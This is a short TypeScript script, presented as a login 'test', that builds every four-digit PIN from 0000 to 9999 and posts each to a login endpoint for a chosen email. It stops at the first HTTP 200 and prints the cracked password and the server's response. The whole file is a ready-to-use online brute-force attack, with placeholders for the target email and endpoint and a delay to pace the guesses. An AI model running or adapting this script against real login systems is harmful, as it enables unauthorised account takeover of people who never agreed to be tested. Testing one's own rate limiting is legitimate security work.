import axios from "axios";
const generatePasswords = (): string[] => {
  const passwords: string[] = [];
  for (let i = 0; i <= 9; i++) {
    for (let j = 0; j <= 9; j++) {
      for (let k = 0; k <= 9; k++) {
        for (let l = 0; l <= 9; l++) {
          passwords.push(`${i}${j}${k}${l}`);
        }
      }
    }
  }
  return passwords;
};

const sleep = (ms: number) => new Promise(res => setTimeout(res, ms));

const testLogin = async () => {
  const passwords = generatePasswords();
  const email = "paste email here"; 
  console.log(`Starting test for ${passwords.length} passwords...`);

  for (let p of passwords) {
    try {
      const res = await axios.post(
        "paste your login endpoint here",
        { email, password: p }
      );

      if (res.status === 200) {
        console.log( p);
        console.log("Response:", res.data);
        break; 
      }
    } catch (err: any) {
      console.log( p, "|", err.response?.data?.msg || err.message);
    }
    await sleep(50); 
  }

  console.log("Test complete.");
};

testLogin();
